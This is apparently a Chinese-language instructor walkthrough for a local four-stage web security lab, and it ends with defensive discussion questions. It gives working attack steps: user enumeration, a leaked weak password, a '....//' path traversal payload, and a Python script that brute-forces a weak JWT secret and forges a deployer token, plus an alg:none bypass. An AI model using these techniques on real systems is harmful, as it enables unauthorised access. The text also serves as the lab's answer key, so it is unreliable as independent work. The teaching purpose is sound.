# 《上線前健檢》教學走查

四關對應 OWASP Top 10 的 A01、A02、A05、A07，難度由簡到難。每關都能在程式外完成，畫面只是即時反應。

## 開場

阿哲剛把站搬到新主機，明天切 DNS 前請同學從外面試打健檢。先請同學只做觀察，不要急著登入：

```sh
curl -i http://127.0.0.1:18791/
curl -s http://127.0.0.1:18791/robots.txt
```

問：`X-Corner-Build`、`X-Backup-Plugin`、HTML 註解分別洩漏了什麼？外掛名稱本身就是之後的入口線索。

## 第一關：Recon

`robots.txt` 的 `/corner-admin/` 是廢棄的舊書籤，永遠回 404。真入口在首頁註解，REST API 的 `description` 也寫了一次。不要直接把 `/corner-admin/` 當答案。

`/wp-json/wp/v2/users` 沒登入就回 `slug`、`name`、`description`。帶同學看 WordPress 的預設行為，順便談 `admin` 改名為什麼不夠（slug 仍可列舉）。舊的 `/wp-login.php`（GET 與 POST）和 `/wp-admin/` 在第一關完成前都是 404。

開 `/corner-admin-2023/` 完成第一關。

## 第二關：弱密碼

登入頁會分開回答帳號不存在和密碼不正確。文章〈整理舊密碼〉給了規則（站名加四碼月日），〈關於這裡〉給了站名來源，舊手機 8 月 15 日的照片與對話補上日期。組合是 `corner0815`。

登入後控制台有一組 viewer JWT，先讓同學 decode 看 payload，先別動，那是第四關的材料。

## 第三關：路徑穿越

後台 Corner Backup 只列出檔名。清單的連結直接點會 404，因為外掛把 `file` 接在 `uploads` 後面。原始碼在 `download.phps`：

```php
$file = str_replace( '../', '', $_GET['file'] );
```

先試 `file=../../backups/corner.env`，會 404，因為 `../` 被移掉。改用 `....//`，取代後留下 `../`，兩層就離開 uploads。錯誤訊息會印出解析後路徑，可以拿來校正層數。成功時不再回傳路徑標頭。

如果學生先開終端機，`ls -l /var/www/corner/backups` 會看到 `root www-data 640`，`cat`、`grep`、`head`、`tail` 和 `sha256sum` 都會被拒。這是刻意的：`owen` 不是網站使用者。

讀到 `corner.env`：Flag、API 用法、密鑰格式 `corner-deploy-<4位小寫hex>`（`0000-ffff`），以及「驗證時直接照 header 的 alg 走」那句。`/backups/` 在 nginx 是 deny，所以只能走外掛。

## 第四關：簽章與權限

`GET /api/internal/status` 帶 viewer token 會 200，並回一組新的 viewer token。`POST /api/internal/restore` 會 403，回覆需要 `deployer` 角色。

後台 API 頁面直接寫出 token 結構（`header.payload` 兩段 base64url 加點、尾巴接 HS256 簽章、`role` 填 `deployer`、`exp` 有填就得是未來時間），學生不必另外去查 JWT 怎麼編碼；該頁只交代格式，密鑰與爆破仍要自己想。

兩條路都可以：

1. **離線爆破弱密鑰（主線）**：手上有控制台給的合法 `viewer` JWT，寫 15 行 Python 或 JS 在本機跑完 `0000`～`ffff`（65,536 種，不到 1 秒），比對 HMAC-SHA256 簽章就能找出 `corner-deploy-7f2a`，再用這組密鑰簽出 `role: "deployer"` 的 HS256 JWT。
2. **演算法繞過（進階）**：把 header 改成 `{"alg":"none"}`，簽章留空。伺服器只讀 header 就決定要不要驗。

```sh
# 範例：利用 viewer token 離線爆破密鑰並重簽 deployer token
python3 - "$VIEWER_TOKEN" <<'PY' > token
import base64, hashlib, hmac, json, sys
head, payload, sig = sys.argv[1].split(".")
msg = f"{head}.{payload}".encode()
want = base64.urlsafe_b64decode(sig + "==")
secret = next(
    f"corner-deploy-{n:04x}".encode()
    for n in range(0x10000)
    if hmac.compare_digest(hmac.new(f"corner-deploy-{n:04x}".encode(), msg, hashlib.sha256).digest(), want)
)
b = lambda v: base64.urlsafe_b64encode(json.dumps(v).encode()).rstrip(b"=").decode()
h, p = b({"alg": "HS256", "typ": "JWT"}), b({"role": "deployer"})
s = base64.urlsafe_b64encode(hmac.new(secret, f"{h}.{p}".encode(), hashlib.sha256).digest()).rstrip(b"=").decode()
print(f"{h}.{p}.{s}")
PY
curl -X POST -H "Authorization: Bearer $(cat token)" \
  -H 'Content-Type: application/json' -d '{"snapshot":"2023-11-12"}' \
  http://127.0.0.1:18791/api/internal/restore
```

成功後首頁換回兩杯咖啡，印表機印出回條。

## 收尾討論

- 為什麼 `str_replace` 不是好的正規化？`realpath` 加前綴檢查差在哪？
- 為什麼只拿到一組唯讀 JWT 就能**離線**爆破出 HS256 密鑰？換成 RS256 就能擋掉離線爆破嗎？
- `alg:none` 與「使用可預測的弱密鑰」各自該怎麼防？
- `robots.txt` 擋搜尋引擎等不等於存取控制？
- 如果要修，四個問題各要改哪一行？
